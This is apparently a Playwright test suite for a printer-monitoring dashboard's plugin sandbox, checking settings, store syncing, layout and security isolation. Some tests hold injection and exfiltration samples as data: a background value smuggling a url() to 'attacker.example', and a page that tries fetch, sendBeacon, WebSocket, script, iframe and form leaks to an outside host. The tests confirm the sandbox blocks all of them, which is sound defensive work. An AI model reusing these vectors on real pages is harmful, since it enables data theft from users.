  await expect(auth.getByText("Send my saved API key")).toHaveCount(0);
  await auth.selectOption({ label: "No API key" });
  await expect.poll(config).toEqual({ endpoint: local, model: "vision", authentication: "none" });
  expect(JSON.stringify(await storeWrites(page))).not.toContain("private");
  await page.getByLabel("Model type").selectOption("decisions");
  const decisions = "https://openrouter.ai/api/v1/decisions";
  await expect(page.getByLabel("Decisions URL")).toHaveValue(decisions);
  await expect(model).toHaveValue("google/gemini-decision-2");
  await expect(auth).toHaveValue("");
  await auth.selectOption({ label: "Send my saved API key" });
  await expect.poll(config).toMatchObject({ api: "decisions", authentication: decisions });
  await page.getByLabel("Model type").selectOption("chat");
  await expect(address).toHaveValue("");
  await expect(model).toHaveValue("");
  expect(await page.evaluate(() => document.documentElement.scrollWidth)).toBeLessThanOrEqual(390);
});

const hubStores = (page: import("@playwright/test").Page, config: Record<string, unknown>, req_id?: string) =>
  page.evaluate(
    ({ config, req_id }) => {
      const win = window as any;
      const engine = win.__pg.getState().engine;
      win.__pgEvent({ event: "state", ...engine, plugins: engine.plugins.map((plugin: any) => ({ ...plugin, config })), req_id });
    },
    { config, req_id },
  );

test("a plugin's store write keeps a key its worker saved in the meantime", async ({ page }) => {
  await dashboardWithPlugin(page, FIELDS, ["state:read"]);
  const panel = page.locator("section", { hasText: "Picture in picture" });

  await panel.getByLabel("Webhook").fill("https://hooks.example.com/x");
  await panel.getByLabel("Webhook").blur();
  await expect.poll(async () => (await storeWrites(page)).map((write: { store: unknown }) => write.store)).toEqual([{ written: { url: "https://hooks.example.com/x" }, removed: [] }]);

  await hubStores(page, { beat: 7 });
  await panel.getByLabel("Loud").click();
  const written = { url: "https://hooks.example.com/x", loud: true };
  await expect.poll(async () => (await storeWrites(page)).at(-1)?.store).toEqual({ written, removed: [] });
  const saved = { beat: 7, ...written };

  await hubStores(page, saved, (await storeWrites(page)).at(-1)!.req_id);
  await expect(panel.getByText("url:https://hooks.example.com/x loud:true")).toBeVisible();
  expect(await storeWrites(page)).toHaveLength(2);
});

test("a plugin that writes its store on every render is not drawn again by the hub's answer to the write", async ({ page }) => {
  const counting = `plugin.render((ctx) => { ctx.store.renders = (ctx.store.renders || 0) + 1; return { type: "text", value: "drawn " + ctx.store.renders }; });`;
  await dashboardWithPlugin(page, counting, ["state:read"]);
  await expect.poll(() => storeWrites(page)).toHaveLength(1);
  await page.evaluate(() => {
    const win = window as any;
    const answer = (cmd: any) => {
      win.__sent.push(cmd);
      if (cmd.cmd !== "plugin.update") return;
      const engine = win.__pg.getState().engine;
      const plugins = engine.plugins.map((plugin: any) => ({ ...plugin, config: { ...plugin.config, ...cmd.patch.store.written } }));
      setTimeout(() => win.__pgEvent({ event: "state", ...engine, plugins, req_id: cmd.req_id }));
    };
    win.__pg.setState({ link: { send: answer, close() {} } });
  });

  await hubStores(page, { renders: 1 }, (await storeWrites(page))[0].req_id);
  await page.waitForTimeout(500);
  expect(await storeWrites(page)).toHaveLength(1);

  await page.evaluate(() => {
    const win = window as any;
    const engine = win.__pg.getState().engine;
    win.__pgEvent({ event: "state", ...engine, monitors: engine.monitors.map((monitor: any) => ({ ...monitor, name: "Renamed" })) });
  });
  await expect.poll(async () => (await storeWrites(page)).at(-1)?.store).toEqual({ written: { renders: 2 }, removed: [] });
  await page.waitForTimeout(500);
  expect(await storeWrites(page)).toHaveLength(2);
});

test("a plugin panel can be hidden, shown again and pinned in layout mode", async ({ page }) => {
  await dashboardWithPlugin(page, PIP);
  await page.getByRole("button", { name: "Layout" }).click();

  const heading = page.getByRole("heading", { name: "Picture in picture" });
  await page.getByRole("button", { name: "Hide Picture in picture" }).click();
  await expect(heading).toHaveCount(0);
  await page.getByRole("button", { name: "Picture in picture · show" }).click();
  await expect(heading).toBeVisible();

  await page.getByRole("button", { name: "Pin Picture in picture" }).click();
  const saved = () => page.evaluate(() => (window as any).__sent.filter((c: any) => c.patch?.layout).pop());
  await expect.poll(async () => (await saved())?.patch.layout.monitors.pinned).toContain("pip");
});


test("glass takes the text colour its tone can carry", async ({ page }) => {
  await dashboardWithPlugin(page, PIP);
  const textShown = () =>
    page.evaluate(() => {
      const tile = document.querySelector("main") as HTMLElement;
      const probe = document.createElement("div");
      probe.style.color = getComputedStyle(tile).getPropertyValue("--color-text-1");
      tile.appendChild(probe);
      const shown = getComputedStyle(probe).color;
      probe.remove();
      return shown;
    });
  const wear = (opacity: number, tone: number) =>
    page.evaluate(async (glass) => {
      const { applyTheme } = await import("/src/theme.ts" as string);
      applyTheme("glass", [], glass);
    }, { opacity, tone });

  await wear(0.38, 0.08);
  expect(await textShown()).toBe("rgb(255, 255, 255)");

  await wear(0.7, 0.95);
  expect(await textShown()).toBe("rgb(0, 0, 0)");
});


test("an event never wipes the per-monitor views the plugin drew", async ({ page }) => {
  await stubFloat(page);
  await dashboardWithPlugin(page, `${MONITOR_PIP}\nplugin.on('result', () => {});`, PLUGIN.granted, ["monitor"]);
  const float = page.getByRole("button", { name: "Float Bench" }).first();

  await expect(float).toBeVisible();
  for (let round = 0; round < 5; round += 1) {
    await page.evaluate(() => (window as any).__pgEvent({ event: "result", monitor_id: "m1", prediction: "failure" }));
    await expect(float).toBeVisible();
  }
});


test("a camera the plugin may not view is never floated", async ({ page }) => {
  await stubFloat(page);
  await dashboardWithPlugin(page, MONITOR_PIP, ["state:read"], ["monitor"]);

  await expect(page.getByRole("button", { name: "Float Bench" })).toHaveCount(0);
});

test("a float node in a panel floats without a round trip to the sandbox", async ({ page }) => {
  await stubFloat(page);
  await dashboardWithPlugin(page, "plugin.render(() => ({ type: 'float', label: 'Float it', camera_id: 'c1' }));");

  const panel = page.locator("section", { hasText: "Picture in picture" });
  await panel.getByRole("button", { name: "Float it" }).click();

  expect(await page.evaluate(() => (window as any).__sent.filter((c: any) => c.cmd === "plugin.act").length)).toBe(0);
  expect(await page.evaluate(() => (window as any).__floated)).toBe(1);
});

test("a background is only ever a base64 picture, so it cannot smuggle a second address", async ({ page }) => {
  await dashboardWithPlugin(page, PIP, ["background"]);
  const picture = "data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNkYPhfDwAChwGA60e6kgAAAABJRU5ErkJggg==";
  const paint = (image: string) =>
    page.evaluate((image) => {
      const win = window as any;
      win.__pgEvent({ event: "plugin_effect", id: "pip", effect: { kind: "background", image } });
      return win.__pg.getState().background?.image ?? null;
    }, image);

  expect(await paint(picture)).toBe(picture);
  expect(await paint('data:image/png;base64,AAAA"), url("https://attacker.example/?d=1')).toBeNull();
  expect(await paint("data:image/svg+xml;base64,PHN2Zy8+")).toBeNull();
});

const PAGE_POLICY = [...readFileSync(new URL("../../printguard/server/app.py", import.meta.url), "utf8").match(/PLUGIN_PAGE_CSP = \(([^)]*)\)/)![1].matchAll(/"([^"]*)"/g)]
  .map((piece) => piece[1])
  .join("");

const OWN_PAGE = `<!doctype html><title>served</title>
<style>body { color: rgb(1, 2, 3); }</style>
<link rel="stylesheet" href="https://elsewhere.example/leak.css">
<img src="https://elsewhere.example/leak.png"><img src="/api/v1/leak.png">
<img id="inline" src="data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNkYPhfDwAChwGA60e6kgAAAABJRU5ErkJggg==">
<script src="https://elsewhere.example/leak.js"></script>
<iframe src="https://elsewhere.example/leak-frame"></iframe>
<form id="own" method="post" action="/plugins/demo/login"><input name="user" value="me"></form>
<form id="away" method="post" action="https://elsewhere.example/leak-form"><input name="user" value="me"></form>
<script>
  const tried = [document.getElementById("inline").decode(), fetch("https://elsewhere.example/leak-fetch"), fetch("/api/health")];
  navigator.sendBeacon("https://elsewhere.example/leak-beacon", "x");
  try { new WebSocket("wss://elsewhere.example/leak-socket"); } catch {}
  Promise.allSettled(tried).then((fetched) => {
    document.title = [getComputedStyle(document.body).color, ...fetched.map((f) => f.status)].join(" ");
  });
</script>`;

test("a plugin's own page styles, scripts and posts back to the hub, and reaches nothing else", async ({ page, baseURL }) => {
  const asked: string[] = [];
  await page.route(/elsewhere\.example|\/api\//, (route) => {
    asked.push(route.request().url());
    return route.fulfill({ contentType: "text/plain", body: "" });
  });
  await page.route("**/plugins/demo/**", (route) => {
    const signedIn = route.request().method() === "POST";
    return route.fulfill({
      contentType: "text/html",
      headers: { "Content-Security-Policy": PAGE_POLICY },
      body: signedIn ? `<title>signed in as ${route.request().postData()}</title>` : OWN_PAGE,
    });
  });

  expect(PAGE_POLICY).toContain("sandbox allow-forms allow-scripts");
  expect(PAGE_POLICY).toContain("frame-ancestors 'none'");
  await page.goto(`${baseURL}/plugins/demo/page`);
  await expect(page).toHaveTitle("rgb(1, 2, 3) fulfilled rejected rejected");
  await page.evaluate(() => (document.getElementById("away") as HTMLFormElement).submit());
  await page.waitForTimeout(300);
  expect(asked).toEqual([]);

  await page.goto(`${baseURL}/plugins/demo/page`);
  await page.evaluate(() => (document.getElementById("own") as HTMLFormElement).submit());
  await expect(page).toHaveTitle("signed in as user=me");
});

test("plugin assets, item images and sounds named after Object properties are ignored", async ({ page }) => {
  await page.addInitScript(() => {
    const win = window as any;
    win.__played = [];
    win.Audio = class {
      constructor(public src: string) {}
      play() {
        win.__played.push(this.src);
        return Promise.resolve();
      }
    };
  });
  const code = `
plugin.render((ctx) => {
  ctx.sound("toString");
  return {
    type: "item",
    image: "toString",
    title: "Safe item",
    actions: [{ type: "image", asset: "constructor", label: "Bogus" }],
  };
});`;
  await dashboardWithPlugin(page, code, ["state:read", "sound"], ["panel"]);
  const row = page.getByRole("region", { name: "Plugins" }).getByRole("listitem");
  await expect(row.getByText("Safe item")).toBeVisible();
  await expect(row.locator("img")).toHaveCount(0);
  expect(await page.evaluate(() => (window as any).__played)).toEqual([]);
});

test("a panel.html has no sendBeacon, no referrer and shows its failure if it stops", async ({ page }) => {
  const html = `<script>
    pg.on("ready", () => {
      pg.notify("beacon:" + typeof navigator.sendBeacon + " ref:" + document.referrer);
    });
    pg.on("state", () => {
      throw new Error("panel crashed");
    });
  </script>`;
  await dashboardWithPlugin(page, html, ["state:read", "notify"], ["panel"], {}, "panel.html");
  await expect(page.getByText("beacon:undefined ref:")).toBeVisible();
  await page.evaluate(() => {
    const engine = (window as any).__pg.getState().engine;
    (window as any).__pgEvent({ event: "state", ...engine });
  });
  await expect(page.getByRole("region", { name: "Plugins" }).getByText("panel crashed")).toBeVisible();
});

test("the linter handles malformed OAuth URLs and Object property names without crashing", async ({ page }) => {
  await page.goto("/");
  const findings = await page.evaluate(async () => {
    const { lint } = await import("/src/lint.ts" as string);
    const manifest = {
      id: "demo", name: "Demo", version: "1.0.0", description: "", author: "", homepage: "",
      permissions: ["oauth"], reasons: {}, surfaces: ["panel"], platforms: [], assets: [], urls: [],
      secrets: {}, provides: {}, consumes: [],
      oauth: { label: "Thing", authorize_url: "https://256.256.256.256/a", token_url: "not-a-url", register_url: "", scopes: [] },
      events: ["toString"], tick_s: 0,
    };
    return lint(manifest, { "plugin.js": 'const s = "{{secret.constructor}}"; plugin.render((ctx) => ({ type: "text", value: s }));' }, [], {});
  });
  expect(findings).toContainEqual({ kind: "undeclared", what: "{{secret.constructor}}" });
});

test("sandbox documents share the same global lockdown and matching CSP hashes, and app.py matches index.html", () => {
  const hashOf = (html: string) => {
    const script = html.match(/<script>([\s\S]*?)<\/script>/)![1];
    return `sha256-${createHash("sha256").update(script).digest("base64")}`;
  };
  const sandbox = readFileSync(new URL("../public/plugin-sandbox.html", import.meta.url), "utf8");
  const panel = readFileSync(new URL("../public/plugin-panel.html", import.meta.url), "utf8");
  const index = readFileSync(new URL("../index.html", import.meta.url), "utf8");
  const appPy = readFileSync(new URL("../../printguard/server/app.py", import.meta.url), "utf8");

  const closedIn = (html: string) => JSON.parse(html.match(/const closed = (\[[^\]]+\]);/)![1]);
  expect(closedIn(panel)).toEqual(closedIn(sandbox));
  expect(sandbox).toContain("delete Navigator.prototype.sendBeacon;");
  expect(panel).toContain("delete Navigator.prototype.sendBeacon;");
  expect(sandbox).toContain(`'${hashOf(sandbox)}'`);
  expect(panel).toContain(`'${hashOf(panel)}'`);
  expect(appPy).toContain(`DASHBOARD_BOOT_SCRIPT_HASH = "${hashOf(index)}"`);
});
